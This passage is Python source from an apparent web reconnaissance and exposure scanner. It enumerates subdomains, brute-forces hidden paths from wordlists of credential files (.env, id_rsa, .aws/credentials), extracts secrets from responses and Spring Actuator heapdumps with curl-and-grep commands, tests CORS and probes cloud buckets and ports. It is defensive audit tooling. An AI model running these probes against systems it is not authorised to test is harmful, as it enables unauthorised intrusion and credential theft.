            if g and len(g) > 4: results.add(g.strip())
    return sorted(list(results))

def extract_endpoints_from_js(text: str) -> list:
    endpoints = set()
    for m in API_ENDPOINT_PATTERN.finditer(text):
        path = m.group(1).strip()
        if len(path) > 4 and not path.endswith(".js") and not path.endswith(".css"): endpoints.add(path)
    return sorted(endpoints)

def extract_nextjs_routes_and_chunks(base_url: str, html_text: str) -> tuple:
    routes, chunks = set(), set()
    try:
        manifest_url = None
        build_id_m = re.search(r'"buildId"\s*:\s*"([a-zA-Z0-9_\-]+)"', html_text)
        if build_id_m:
            bid = build_id_m.group(1)
            manifest_url = f"{base_url.rstrip('/')}/_next/static/{bid}/_buildManifest.js"
        else:
            m = re.search(r'src=["\']([^"\']+/_buildManifest\.js[^"\']*)["\']', html_text)
            if m: manifest_url = urljoin(base_url, m.group(1))
        if manifest_url:
            status, _, body = http_get(manifest_url, timeout=8)
            if status == 200:
                m_text = body.decode("utf-8","replace")
                for r in re.findall(r'["\'](/[^"\']*)["\']\s*:\s*\[', m_text):
                    if not r.startswith("/_"): routes.add(r)
                for c in re.findall(r'["\'](static/chunks/[^"\']+\.js)["\']', m_text):
                    chunks.add(f"{base_url.rstrip('/')}/_next/{c}")
    except Exception: pass
    return sorted(routes), sorted(chunks)

def enum_subdomains_crtsh(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://crt.sh/?q=%.{domain}&output=json", timeout=20)
        if status == 200:
            for entry in json.loads(body):
                for n in entry.get("name_value","").split("\n"):
                    n = n.strip().lstrip("*.")
                    if n.endswith(f".{domain}") or n == domain: subs.add(n.lower())
    except Exception: pass
    return subs

def enum_subdomains_hackertarget(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://api.hackertarget.com/hostsearch/?q={domain}", timeout=10)
        if status == 200:
            for line in body.decode("utf-8","replace").splitlines():
                if "," in line:
                    host = line.split(",")[0].strip().lower()
                    if host.endswith(f".{domain}") or host == domain: subs.add(host)
    except Exception: pass
    return subs

def enum_subdomains_alienvault(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://otx.alienvault.com/api/v1/indicators/domain/{domain}/passive_dns", timeout=12)
        if status == 200:
            for entry in json.loads(body).get("passive_dns",[]):
                h = entry.get("hostname","").strip().lower()
                if h.endswith(f".{domain}") or h == domain: subs.add(h)
    except Exception: pass
    return subs

def enum_subdomains_anubis(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://jldc.me/anubis/subdomains/{domain}", timeout=10)
        if status == 200:
            for s in json.loads(body):
                s = s.strip().lower()
                if s.endswith(f".{domain}") or s == domain: subs.add(s)
    except Exception: pass
    return subs

def enum_subdomains_rapiddns(domain: str) -> set:
    subs = set()
    try:
        status, _, body = http_get(f"https://rapiddns.io/subdomain/{domain}?full=1", timeout=12)
        if status == 200:
            for m in re.finditer(rf'<td>([a-zA-Z0-9_\-\.]+\.{re.escape(domain)})</td>', body.decode("utf-8","replace")):
                subs.add(m.group(1).lower())
    except Exception: pass
    return subs

def enum_subdomains_securitytrails(domain: str, api_key: str) -> set:
    subs = set()
    if not api_key: return subs
    try:
        status, _, body = http_get(f"https://api.securitytrails.com/v1/domain/{domain}/subdomains",headers={"APIKEY":api_key},timeout=15)
        if status == 200:
            for s in json.loads(body).get("subdomains",[]): subs.add(f"{s}.{domain}")
    except Exception: pass
    return subs

def enum_subdomains(domain: str, api_key: str = "") -> list:
    console.print("  → crt.sh + HackerTarget + AlienVault + Anubis + RapidDNS")
    subs = enum_subdomains_crtsh(domain) | enum_subdomains_hackertarget(domain) | \
           enum_subdomains_alienvault(domain) | enum_subdomains_anubis(domain) | \
           enum_subdomains_rapiddns(domain)
    if api_key:
        subs |= enum_subdomains_securitytrails(domain, api_key)
    if domain not in subs: subs.add(domain)
    console.print(f"  Found {len(subs)} subdomain(s)")
    return sorted(subs)

def _resolve_one(host: str) -> dict:
    rec = {"A":[],"CNAME":[],"MX":[],"live":False}
    try:
        if HAS_DNS:
            for rtype in ("A","CNAME","MX"):
                try:
                    for r in dns.resolver.resolve(host, rtype): rec[rtype].append(str(r))
                    if rtype == "A": rec["live"] = True
                except Exception: pass
        else:
            ip = socket.gethostbyname(host)
            rec["A"].append(ip); rec["live"] = True
    except Exception: pass
    return rec

def resolve_dns(hosts: list) -> dict:
    results = threaded_map(_resolve_one, hosts, label="dns")
    return {host: rec for host, rec in results if rec is not None}

def check_dns_takeover(host: str, cnames: list) -> Optional[dict]:
    for cname in cnames:
        for svc, fingerprint in TAKEOVER_FINGERPRINTS.items():
            if svc in cname:
                try:
                    _, _, body = http_get(f"https://{host}", timeout=8)
                    if fingerprint.lower() in body.decode("utf-8","replace").lower():
                        return {"host":host,"cname":cname,"service":svc,"fingerprint":fingerprint,"command":f'curl -si "https://{host}"'}
                except Exception: pass
    return None

def _check_live_one(host: str):
    for scheme in ("https","http"):
        url = f"{scheme}://{host}"
        try:
            status, hdrs, body = http_get(url, follow=True, timeout=8)
            h = norm_headers(hdrs)
            return {"host":host,"url":url,"status":status,"server":h.get("server",""),
                    "powered_by":h.get("x-powered-by",""),"redirect":h.get("location","")}
        except Exception:
            continue
    return None

def check_live(hosts: list) -> list:
    results = threaded_map(_check_live_one, hosts, label="live")
    return [r for _, r in results if r]


# ══════════════════════════════════════════════════════════════════════════════
# v5.3 — CONTENT DISCOVERY (hidden folders / files) + body secret extraction
# A high-signal wordlist aimed at HIDDEN & SENSITIVE content (where P1 creds live),
# not a full dirbust. 404-baseline aware, threaded. Runs per live host so the whole
# subdomain surface is covered, not just the homepage.
# ══════════════════════════════════════════════════════════════════════════════
CONTENT_DIRS = [
    "admin","administrator","api","api/v1","api/v2","app","apps","auth","backup","backups",
    "bin","build","cgi-bin","config","console","dashboard","data","db","debug","dev","dist",
    "docs","download","downloads","export","files","git","includes","internal","invoices",
    "lib","log","logs","management","manager","media","migrations","monitoring","node_modules",
    "old","panel","phpmyadmin","adminer","portal","private","prod","public","release","reports",
    "rest","scripts","secure","secret","secrets","server-status","services","settings","setup",
    "sql","src","staging","static","storage","store","swagger","system","temp","test","tests",
    "tmp","tools","upload","uploads","user","users","vendor","web","webadmin","wp-admin",
    "wp-content","wp-includes",".git",".svn",".well-known",".aws",".vscode",".idea",
    "actuator","actuator/env","actuator/health","jolokia","metrics","env","configprops",
]
CONTENT_FILES = [
    ".env",".env.local",".env.dev",".env.prod",".env.production",".env.backup",".env.save",
    ".env.old",".env.bak","env.js","config.js","config.json","config.yml","config.yaml",
    "config.php","configuration.php","settings.py","settings.json","local.settings.json",
    "appsettings.json","appsettings.Development.json","web.config","wp-config.php","wp-config.php.bak",
    "docker-compose.yml","docker-compose.yaml","Dockerfile",".dockercfg",".dockerconfigjson",
    "package.json","composer.json","composer.lock",".npmrc",".yarnrc","yarn.lock",
    "credentials","credentials.json","secrets.json","secret.json","service-account.json",
    "firebase.json",".firebaserc","gcp-credentials.json","aws-credentials",".aws/credentials",
    "backup.sql","dump.sql","database.sql","db.sql","db_backup.sql","data.sql","mysql.sql",
    "backup.zip","backup.tar.gz","backup.tar","site.zip","www.zip","web.zip","app.zip","public.zip",
    ".DS_Store",".git/config",".git/HEAD",".gitignore",".gitlab-ci.yml",".travis.yml",
    "robots.txt","sitemap.xml","crossdomain.xml","phpinfo.php","info.php","test.php","debug.php",
    "debug.log","error.log","access.log","npm-debug.log","id_rsa","id_rsa.pub",".htpasswd",".htaccess",
    "swagger.json","swagger.yaml","openapi.json","openapi.yaml","api-docs","graphql","server.js",
    ".env.example","Makefile","Procfile","terraform.tfstate",".terraform/terraform.tfstate",
]
# backup/leak extensions applied to a few seed names
_BACKUP_SEEDS = ["index","config","app","application","main","backup","db","database","www",
                 "site","admin","web","server","settings","users","dump"]
_BACKUP_EXTS  = [".bak",".old",".zip",".tar.gz",".sql",".save",".orig",".txt",".swp","~",".1"]


def _content_candidates(extra_dirs=None) -> list:
    out = []
    for d in CONTENT_DIRS + (extra_dirs or []):
        out.append("/" + d.strip("/") + "/")
    for f in CONTENT_FILES:
        out.append("/" + f.lstrip("/"))
    for seed in _BACKUP_SEEDS:
        for ext in _BACKUP_EXTS:
            out.append(f"/{seed}{ext}")
    seen, uniq = set(), []
    for p in out:
        if p not in seen:
            seen.add(p); uniq.append(p)
    return uniq


def scan_body_secrets(url: str, body: bytes) -> list:
    """Run the secret regexes over ANY response body (env/config/backup/JS),
    returning masked findings — this is what turns a discovered file into a P1."""
    findings = []
    try:
        text = body.decode("utf-8", "replace")
    except Exception:
        return findings
    if len(text) > 400000:
        text = text[:400000]
    seen = set()
    for name, pat in JS_SECRET_PATTERNS.items():
        if name == "Internal IP":               # low value on its own
            continue
        for match in re.findall(pat, text):
            tok = _longest_token(match)
            if not tok or len(tok) < 8 or tok in seen:
                continue
            seen.add(tok)
            masked = tok[:4] + "***" + tok[-4:] if len(tok) > 12 else "***"
            findings.append({"severity": "High", "category": "exposed-credential",
                "title": f"Exposed credential: {name}",
                "url": url,
                "evidence": f"{name} found in {url} (MASKED): {masked}",
                "command": f'curl -s "{url}"   # locate the {name} and validate it',
                "remediation": f"Rotate the {name} immediately; remove it from the served file; move secrets to a vault/env."})
            if len(findings) >= 12:
                return findings
    return findings


def discover_content(base_url: str, extra_dirs=None, max_candidates: int = 500) -> dict:
    """Brute-force hidden folders/files on one host. 404-baseline aware.

    Returns {"findings":[...], "hits":[(path,status,len)], "forbidden":[urls]}.
    Sensitive 200 bodies are scanned for secrets (exposed-credential findings)."""
    base = base_url.rstrip("/")
    rnd = "/zz" + "".join(random.choices(string.ascii_lowercase, k=16)) + "zz/"
    base_sig, base_status = None, None
    try:
        bs, _bh, bb = http_get(base + rnd, follow=False, timeout=8)
        base_status, base_sig = bs, _norm_body(bb)
    except Exception:
        pass
    cands = _content_candidates(extra_dirs)[:max_candidates]

    def _probe(path):
        url = base + path
        try:
            st, hdrs, body = http_get(url, follow=False, timeout=8)
        except Exception:
            return None
        if st in (404, 410) or st >= 500:
            return None
        sig = _norm_body(body)
        if base_sig and sig == base_sig and (base_status is None or st == base_status):
            return None                               # same as catch-all 404 page
        ct = norm_headers(hdrs).get("content-type", "")
        return {"path": path, "url": url, "status": st, "len": len(body or b""),
                "ct": ct, "body": body if st == 200 else b""}

    results = [r for _, r in threaded_map(_probe, cands, label="content") if r]
    findings, hits, forbidden = [], [], []
    for r in results:
        hits.append((r["path"], r["status"], r["len"]))
        if r["status"] in (401, 403):
            forbidden.append(r["url"])
        # sensitive 200 non-HTML → exposure + secret scan
        if r["status"] == 200 and r["len"] > 0 and not is_html(r["ct"], r["body"]):
            sev = endpoint_severity(r["url"])
            findings.append({"severity": sev if sev != "Info" else "Low", "category": "exposure",
                "title": f"Hidden file/dir exposed: {r['path']}",
                "url": r["url"],
                "evidence": f"HTTP 200, {r['len']} bytes, {r['ct']} (distinct from the 404 page).",
                "command": f'curl -si "{r["url"]}"',
                "remediation": "Remove from webroot or require auth; verify it exposes no secrets/source/data."})
            findings.extend(scan_body_secrets(r["url"], r["body"]))
    return {"findings": findings, "hits": hits, "forbidden": forbidden}

def _sweep_one(base_url: str, path: str):
    url = base_url.rstrip("/") + path
    try:
        status, hdrs, body = http_get(url, follow=False, timeout=8)
        h = norm_headers(hdrs); ct = h.get("content-type","")
        if status == 200 and not is_html(ct, body):
            body_text = body[:300].decode("utf-8","replace")
            if len(body_text.strip()) < 5: return ("pass", f"{url} → 200 (empty)")
            if path.startswith("/.git/HEAD") and not body_text.startswith("ref:"): return ("pass", f"{url} → 200 (not git)")
            if path.startswith("/.git/config") and "[core]" not in body_text: return ("pass", f"{url} → 200 (not git)")
            if path.startswith("/.env") and ("=" not in body_text or "{" in body_text[:50]): return ("pass", f"{url} → 200 (not env)")
            return ("find", {"url":url,"status":status,"content_type":ct,
                             "snippet":body_text.replace("\n"," ").strip()[:180],
                             "command":f'curl -si --noproxy "*" "{url}"'})
        elif status in (401,403):
            is_waf, _ = is_waf_challenge(status, hdrs, body)
            return ("pass", f"{url} → {status}" + (" (WAF block)" if is_waf else " (auth/blocked)"))
        else:
            return ("pass", f"{url} → {status}")
    except Exception:
        return ("pass", f"{url} → error")

def sweep_endpoints(base_url: str) -> tuple:
    findings, passed = [], []
    results = threaded_map(lambda p: _sweep_one(base_url, p), SENSITIVE_PATHS, label="sweep")
    for _, res in results:
        if not res: continue
        kind, val = res
        (findings if kind == "find" else passed).append(val)
    return findings, passed

def check_headers(base_url: str) -> tuple:
    findings, passed = [], []
    try:
        status, hdrs, _ = http_get(base_url, timeout=8)
        h = norm_headers(hdrs)
        for hdr, (sev, impact) in REQUIRED_HEADERS.items():
            val = h.get(hdr,"")
            if not val:
                findings.append({"severity":sev,"header":hdr,"url":base_url,"evidence":f"Header '{hdr}' missing | Impact: {impact}","command":f'curl -sI "{base_url}"',"remediation":"Add via Cloudflare Transform Rule or web server config"})
            else:
                passed.append(f"{hdr}: {val[:60]}")
        # CSP analysis
        csp = h.get("content-security-policy","")
        if csp:
            directives = {}
            for part in csp.split(";"):
                tokens = part.strip().split()
                if tokens: directives[tokens[0].lower()] = tokens[1:]
            script_vals = directives.get("script-src", directives.get("default-src",[]))
            has_nonce = any("nonce-" in v for v in script_vals) or "'strict-dynamic'" in csp
            if "'unsafe-eval'" in script_vals:
                findings.append({"severity":"Low" if has_nonce else "Medium","header":"CSP-unsafe-eval","url":base_url,"evidence":f"unsafe-eval in script-src","command":f'curl -sI "{base_url}"',"remediation":"Remove unsafe-eval; use wasm-unsafe-eval for WASM"})
            if "'unsafe-inline'" in script_vals and not has_nonce:
                findings.append({"severity":"Medium","header":"CSP-unsafe-inline","url":base_url,"evidence":"unsafe-inline without nonce in script-src","command":f'curl -sI "{base_url}"',"remediation":"Use nonces or hashes instead of unsafe-inline"})
        server = h.get("server","")
        if server and any(c.isdigit() for c in server):
            findings.append({"severity":"Low","header":"server-version","url":base_url,"evidence":f"Server: {server}","command":f'curl -sI "{base_url}"',"remediation":"Strip version from Server header"})
    except Exception as e:
        passed.append(f"Header check error: {e}")
    return findings, passed

def check_tls(host: str) -> tuple:
    findings, passed = [], []
    try:
        ctx = ssl.create_default_context()
        with socket.create_connection((host,443), timeout=10) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as s:
                cert = s.getpeercert()
                not_after = cert.get("notAfter","")
                if not_after:
                    exp = datetime.datetime.strptime(not_after, "%b %d %H:%M:%S %Y %Z")
                    days = (exp - datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)).days
                    if days < 30:
                        findings.append({"severity":"High","check":"cert-expiry","host":host,"detail":f"Certificate expires in {days} days","command":f"echo | openssl s_client -connect {host}:443 2>/dev/null | openssl x509 -noout -dates"})
                    else:
                        passed.append(f"TLS cert valid {days} days")
                cipher = s.cipher()
                passed.append(f"Cipher: {cipher[0]}/{cipher[1]}")
                if cipher[0] and any(w in cipher[0].upper() for w in ["RC4","DES","NULL","EXPORT","MD5"]):
                    findings.append({"severity":"High","check":"weak-cipher","host":host,"detail":f"Weak cipher: {cipher[0]}","command":"","remediation":"Disable weak ciphers"})
    except Exception as e:
        passed.append(f"TLS error: {e}")
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", DeprecationWarning)
        for ver_name, attr in [("TLS 1.0","TLSv1"),("TLS 1.1","TLSv1_1")]:
            ver = getattr(ssl.TLSVersion, attr, None)
            if ver is None: passed.append(f"{ver_name}: not testable"); continue
            try:
                ctx2 = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                ctx2.check_hostname = False; ctx2.verify_mode = ssl.CERT_NONE
                ctx2.minimum_version = ver; ctx2.maximum_version = ver
                with socket.create_connection((host,443), timeout=8) as sock:
                    with ctx2.wrap_socket(sock, server_hostname=host):
                        findings.append({"severity":"High","check":"legacy-tls","host":host,"detail":f"{host} accepts {ver_name}","command":f"openssl s_client -connect {host}:443 -{attr.lower()}","remediation":"Set min TLS to 1.2"})
            except ssl.SSLError: passed.append(f"{ver_name}: rejected ✓")
            except Exception as e: passed.append(f"{ver_name}: {e}")
    return findings, passed

def check_cors(base_url: str, test_origins: list) -> list:
    """Reflected-origin CORS audit — FP-hardened.

    Correctness rules (the v5.2.1 fix for the 'reflects its own origin = High'
    false-positive storm):
      • EXACT match only (acao == origin), not substring — so 'https://site'
        does not 'match' 'https://site.evil.com'.
      • SAME-ORIGIN reflection (acao == the target's own origin) is NORMAL and is
        never reported.
      • Results are DEDUPED into at most one finding per class (arbitrary-foreign,
        null, wildcard) per URL — not one per origin.
      • A reflected foreign origin + credentials is only *potentially* High and is
        labelled 'needs sensitive-data confirmation' — a health/empty/public
        endpoint is explicitly called out as not reportable.
    """
    from urllib.parse import urlsplit
    p = urlsplit(base_url)
    own = f"{p.scheme}://{p.netloc}".lower()
    findings = []
    reflected_foreign, null_creds, wildcard, wildcard_creds = [], False, False, False
    body_len = 0
    for origin in test_origins:
        try:
            _, hdrs, body = http_get(base_url, headers={"Origin": origin}, timeout=8)
        except Exception:
            continue
        h = norm_headers(hdrs)
        acao = (h.get("access-control-allow-origin", "") or "").strip()
        acac = "true" in (h.get("access-control-allow-credentials", "") or "").lower()
        if not acao:
            continue
        body_len = max(body_len, len(body or b""))
        if acao == "*":
            wildcard = True; wildcard_creds = wildcard_creds or acac
            continue
        if acao.lower() == origin.lower():
            if origin.lower() == own:
                continue                      # same-origin reflection = normal, NOT a bug
            if origin == "null":
                null_creds = null_creds or acac
            else:
                reflected_foreign.append((origin, acac))

    if reflected_foreign:
        creds = any(c for _, c in reflected_foreign)
        origins_list = ", ".join(o for o, _ in reflected_foreign[:6])
        tiny = body_len <= 64
        if creds:
            sev = "High"
            note = ("Server reflects ARBITRARY foreign origins with "
                    "Access-Control-Allow-Credentials:true → cross-origin theft of "
                    "authenticated data — BUT only reportable if THIS endpoint returns "
                    "credentialed/sensitive content. "
                    + ("This response body is tiny/empty (likely a health/stub endpoint) → "
                       "confirm on a data-returning authenticated endpoint before reporting."
                       if tiny else
                       "Confirm it returns per-user/sensitive data (not public content)."))
        else:
            sev = "Low"
            note = ("Reflects arbitrary foreign origins WITHOUT credentials — limited impact "
                    "(no cookie-authenticated data crosses). Usually not reportable alone.")
        findings.append({"origin": origins_list, "severity": sev, "url": base_url,
            "evidence": f"ACAO reflects foreign origin(s): {origins_list} | ACAC:{creds} | body≈{body_len}B. {note}",
            "command": f'curl -si -H "Origin: https://evil.example.com" "{base_url}" | grep -i access-control',
            "remediation": "Allowlist EXACT known origins; never reflect the Origin header with Allow-Credentials:true."})
    if null_creds:
        findings.append({"origin": "null", "severity": "High", "url": base_url,
            "evidence": "ACAO: null | ACAC: true — exploitable from a sandboxed iframe (origin 'null'). "
                        "Still requires this endpoint to return sensitive/credentialed data.",
            "command": f'curl -si -H "Origin: null" "{base_url}" | grep -i access-control',
            "remediation": "Never allow the 'null' origin with credentials."})
    if wildcard:
        findings.append({"origin": "*", "severity": "Info", "url": base_url,
            "evidence": f"ACAO: * (credentials:{wildcard_creds}). Wildcard is safe for truly PUBLIC data; "
                        "browsers block credentialed wildcard. Report only if it fronts sensitive data.",
            "command": f'curl -si -H "Origin: https://evil.example.com" "{base_url}" | grep -i access-control',
            "remediation": "Scope CORS to specific origins if the resource is not fully public."})
    return findings

def check_exposures(base_url: str) -> list:
    findings = []
    checks = [
        ("/.well-known/jwks.json","Info","JWKS endpoint exposed"),
        ("/.well-known/openid-configuration","Info","OIDC config exposed"),
        ("/main.js.map","Medium","Webpack source map exposed"),
        ("/app.js.map","Medium","Webpack source map exposed"),
        ("/.git/HEAD","Critical","Git HEAD exposed"),
        ("/.git/config","Critical","Git config exposed"),
    ]
    for path, sev, title in checks:
        url = base_url.rstrip("/") + path
        try:
            status, hdrs, body = http_get(url, follow=False, timeout=8)
            h = norm_headers(hdrs); ct = h.get("content-type","")
            if status == 200 and not is_html(ct, body):
                body_text = body[:300].decode("utf-8","replace")
                if path == "/.git/HEAD" and not body_text.startswith("ref:"): continue
                if path == "/.git/config" and "[core]" not in body_text: continue
                if len(body_text.strip()) == 0: continue
                findings.append({"severity":sev,"title":title,"url":url,"content_type":ct,"snippet":body_text.replace("\n"," ").strip()[:150],"command":f'curl -si "{url}"',"remediation":"Block at WAF or remove from webroot"})
        except Exception: pass
    return findings

ACTUATOR_SECRET_KEYS = re.compile(
    r"(pass(word|wd)?|secret|private[_-]?key|api[_-]?key|access[_-]?key|token|"
    r"credential|aws[_-]?secret|datasource\.?url|jdbc|mongodb|connection[_-]?string|"
    r"rds|sa[_-]?password|client[_-]?secret)", re.I)
# jdbc:mysql://user:pass@host / mongodb://user:pass@host etc.
_DB_URI_CREDS = re.compile(r"\b((?:jdbc:)?[a-z]+://)([^:/@\s]+):([^@/\s]+)@", re.I)


def _walk_json(obj, prefix=""):
    """Yield (dotted_key, value) for every scalar in a nested JSON structure."""
    if isinstance(obj, dict):
        for k, v in obj.items():
            yield from _walk_json(v, f"{prefix}.{k}" if prefix else str(k))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            yield from _walk_json(v, f"{prefix}[{i}]")
    else:
        yield prefix, obj


def audit_actuator(base_url: str) -> list:
    """Pull Spring Actuator /env, /configprops (+ non-/actuator variants) and extract
    leaked secrets (DB creds, AWS keys, tokens). Reports Critical with MASKED values
    only when a real secret value is present — not merely because the endpoint exists."""
    findings = []
    base = base_url.rstrip("/")
    candidates = ["/actuator/env", "/actuator/configprops", "/env", "/configprops",
                  "/actuator/heapdump"]
    for path in candidates:
        url = base + path
        try:
            st, hdrs, body = http_get(url, follow=False, timeout=10)
        except Exception:
            continue
        if st != 200 or not body:
            continue
        ct = norm_headers(hdrs).get("content-type", "")
        if path.endswith("heapdump"):
            # a reachable heapdump is itself high-impact (contains in-memory secrets)
            if len(body) > 10000 and (b"\x00" in body[:64] or "octet-stream" in ct):
                findings.append({"severity": "High", "category": "actuator",
                    "title": "Spring Actuator heapdump downloadable (in-memory secrets)",
                    "url": url,
                    "evidence": f"{len(body)} bytes of heap returned (HTTP 200). Contains live credentials/tokens.",
                    "command": f'curl -s "{url}" -o heap.bin && strings heap.bin | grep -iE "password|secret|aws|jdbc"',
                    "remediation": "Disable management.endpoint.heapdump / restrict actuator to an internal mgmt port with auth."})
            continue
        if "json" not in ct and not body.lstrip()[:1] in (b"{", b"["):
            continue
        try:
            data = json.loads(body.decode("utf-8", "replace"))
        except Exception:
            continue
        leaks = []
        for key, val in _walk_json(data):
            sval = str(val)
            if not sval or sval in ("******", "null", "True", "False"):
                continue
            # DB/connection URI with inline credentials = always a real leak
            m = _DB_URI_CREDS.search(sval)
            if m:
                leaks.append((key or "datasource", f"{m.group(1)}{m.group(2)}:***MASKED***@…"))
                continue
            # sensitive key name with a substantive, non-masked value
            leaf = key.split(".")[-1]
            if ACTUATOR_SECRET_KEYS.search(leaf) and len(sval) >= 6 and "*" not in sval \
                    and sval.lower() not in ("none", "changeit", "password"):
                masked = sval[:2] + "***" + sval[-2:] if len(sval) > 8 else "***"
                leaks.append((key, masked))
        if leaks:
            sample = "; ".join(f"{k}={v}" for k, v in leaks[:6])
            is_db = any("://" in v for _, v in leaks)
            findings.append({"severity": "Critical", "category": "actuator",
                "title": f"Secrets exposed via Spring Actuator {path}"
                         + (" (DB credentials)" if is_db else ""),
                "url": url,
                "evidence": f"{len(leaks)} sensitive value(s) returned unauthenticated (MASKED): {sample}",
                "command": f'curl -s "{url}" | jq . | grep -iE "pass|secret|jdbc|aws|token|key"',
                "remediation": "Secure Actuator: management.endpoints.web.exposure.exclude=* or require auth + bind to an "
                               "internal port; rotate every exposed credential immediately."})
            break   # one strong finding per host is enough
    return findings


def collect_js_urls(base_url: str) -> tuple:
    js_urls, routes = set(), set()
    try:
        _, _, body = http_get(base_url, timeout=10)
        text = body.decode("utf-8","replace")
        for m in re.finditer(r'src=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']', text):
            src = m.group(1)
            if src.startswith("http"): js_urls.add(src)
            elif src.startswith("//"): js_urls.add("https:"+src)
            elif src.startswith("/"): js_urls.add(f"{urlparse(base_url).scheme}://{urlparse(base_url).netloc}{src}")
        nxt_routes, nxt_chunks = extract_nextjs_routes_and_chunks(base_url, text)
        routes.update(nxt_routes); js_urls.update(nxt_chunks)
    except Exception: pass
    return sorted(list(js_urls))[:60], sorted(list(routes))

def scan_js_secrets(js_url: str) -> tuple:
    secrets, endpoints = [], []
    try:
        status, _, body = http_get(js_url, timeout=10)
        if status != 200: return secrets, endpoints
        text = body.decode("utf-8","replace")
        endpoints = extract_endpoints_from_js(text)
        for name, pattern in JS_SECRET_PATTERNS.items():
            matches = re.findall(pattern, text)
            if not matches: continue

            if name == "Password in URL":
                matches = [m for m in matches if is_valid_secret_url(m)]
                if not matches: continue
                sample = mask_url_password(matches[0])
            else:
                sample = _longest_token(matches[0])[:60]

            # JWT: emit only the structured crypto findings — no duplicate generic row.
            if name == "JWT Token":
                for token_match in matches[:3]:
                    for jf in audit_jwt_token(_longest_token(token_match), js_url):
                        secrets.append({
                            "severity":jf["severity"],"type":jf.get("type","jwt"),
                            "url":js_url,"detail":jf.get("title","JWT issue"),
                            "sample":_longest_token(token_match)[:40]+"...","command":jf.get("command",""),
                            "remediation":jf.get("remediation","Rotate token")
                        })
                continue

            # Entropy gate for FP-prone patterns: a low-randomness match (e.g. a
            # repeated placeholder in minified JS) is dropped rather than reported.
            if name in ENTROPY_GATED:
                token = _longest_token(matches[0])
                core = re.sub(r'^(sk-|AIza|Bearer\s+)', '', token, flags=re.I)
                if shannon_entropy(core) < 3.2:
                    continue

            sev = SECRET_SEVERITY.get(name, "Medium")
            secrets.append({"severity":sev,
                "type":name,"url":js_url,"detail":f"{len(matches)} match(es) of '{name}'","sample":sample,
                "command":f'curl -s "{js_url}" | grep -aEo "{pattern[:40]}"',
                "remediation":"Verify the key is live, then rotate it and remove from client-side code"})
    except Exception: pass
    return secrets, endpoints

def check_s3_buckets(domain: str) -> list:
    findings = []
    base = domain.split(".")[0]
    parts = [base, domain.replace(".","-"), domain.replace(".","")]
    prefixes = ["","dev-","staging-","prod-","backup-","data-","assets-","media-","static-","files-","uploads-","logs-"]
    buckets = set()
    for p in parts:
        for pref in prefixes:
            buckets.add(f"{pref}{p}")
            if pref: buckets.add(f"{p}-{pref.rstrip('-')}")
    for bucket in list(buckets)[:25]:
        for endpoint in [
            f"https://{bucket}.s3.amazonaws.com",
            f"https://storage.googleapis.com/{bucket}",
        ]:
            try:
                status, _, body = http_get(endpoint, timeout=5)
                snippet = body[:200].decode("utf-8","replace")
                if status == 200:
                    findings.append({"severity":"Critical","bucket":bucket,"detail":f"Cloud storage publicly readable: {bucket}","snippet":snippet[:100],"command":f'curl -si "{endpoint}"',"remediation":"Set bucket ACL to private"})
                elif status == 403:
                    findings.append({"severity":"Info","bucket":bucket,"detail":f"Bucket exists but private: {bucket}","command":f'curl -si "{endpoint}"'})
            except Exception: pass
    return findings

# ══════════════════════════════════════════════════════════════════════════════
# v5.4 — IN-PROCESS PORT SCAN (asyncio TCP connect; stdlib only, no nmap/raw sockets)
# A light connect-scan + banner grab. Open management/DB ports become findings and
# banners feed the tech fingerprint → CVE engine. Gated behind --ports / profiles.
# ══════════════════════════════════════════════════════════════════════════════
TOP_100_PORTS = [21, 22, 23, 25, 53, 80, 81, 88, 110, 111, 135, 139, 143, 161, 389,
                 443, 445, 465, 587, 631, 636, 873, 990, 993, 995, 1025, 1080, 1433,
                 1521, 1723, 2049, 2082, 2083, 2086, 2087, 2095, 2096, 2181, 2375,
                 2376, 3000, 3128, 3268, 3306, 3389, 4443, 4444, 5000, 5060, 5432,
                 5555, 5601, 5672, 5900, 5984, 6379, 7001, 7077, 7474, 8000, 8008,
                 8009, 8080, 8081, 8088, 8089, 8090, 8161, 8222, 8443, 8500, 8686,
                 8761, 8834, 8888, 9000, 9042, 9090, 9092, 9200, 9300, 9418, 9443,
                 9999, 10000, 11211, 15672, 27017, 27018, 28017, 50000, 50070]
# top1000 = top100 plus a wide sweep of common service ports
TOP_1000_PORTS = sorted(set(TOP_100_PORTS) | set(range(1, 1025)) |
                        {1521, 2049, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200,
                         11211, 27017})
PORT_SERVICE_HINTS = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns", 80: "http",
    110: "pop3", 111: "rpcbind", 135: "msrpc", 139: "netbios", 143: "imap",
    161: "snmp", 389: "ldap", 443: "https", 445: "smb", 465: "smtps",
    587: "smtp-sub", 636: "ldaps", 873: "rsync", 993: "imaps", 995: "pop3s",
    1433: "mssql", 1521: "oracle", 2049: "nfs", 2375: "docker-api", 2376: "docker-tls",
    3306: "mysql", 3389: "rdp", 5432: "postgres", 5601: "kibana", 5672: "amqp",
    5900: "vnc", 5984: "couchdb", 6379: "redis", 7474: "neo4j", 8080: "http-alt",
    8443: "https-alt", 8500: "consul", 9042: "cassandra", 9200: "elasticsearch",
    11211: "memcached", 15672: "rabbitmq-mgmt", 27017: "mongodb", 50070: "hadoop",
}
# Ports that should essentially never face the internet → Medium exposure findings.
RISKY_PORTS = {21, 23, 135, 139, 445, 1433, 1521, 2049, 2375, 2376, 3306, 3389,
               5432, 5900, 5984, 6379, 7474, 9042, 9200, 11211, 15672, 27017,
               28017, 50000, 50070}


async def _probe_port(host, port, timeout):
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port),
                                                timeout=timeout)
    except Exception:
        return None
    banner = ""
    try:
        data = await asyncio.wait_for(reader.read(256), timeout=1.5)
        banner = data.decode("latin-1", "replace").replace("\r", " ").replace("\n", " ").strip()
    except Exception:
        pass
    try:
        writer.close()
    except Exception:
        pass
    return (port, banner)


async def _scan_host_ports(host, ports, timeout, concurrency):
